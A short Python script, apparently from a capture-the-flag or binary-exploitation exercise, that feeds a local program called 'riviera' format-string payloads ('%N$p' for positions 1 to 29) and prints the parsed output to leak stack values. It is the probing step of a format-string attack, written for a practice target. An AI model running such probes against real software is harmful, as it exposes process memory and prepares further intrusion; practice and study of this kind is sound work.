#!/bin/python3
# 1-printer.py

import subprocess
import re

for i in range(1, 30):

    payload = f"%{i}$p\nAAAAAAAAAAAAAAAAAAAAAAA\n"

    result = subprocess.run(
        ["./riviera"],
        input=payload,
        capture_output=True,
        text=True
    )

    output = result.stdout
    print("-----", i)
    matches = re.findall(r'tag=(.*?)\s+msg=(.*)', output)
    for tag, msg in matches:
        print(f"TAG: {tag}")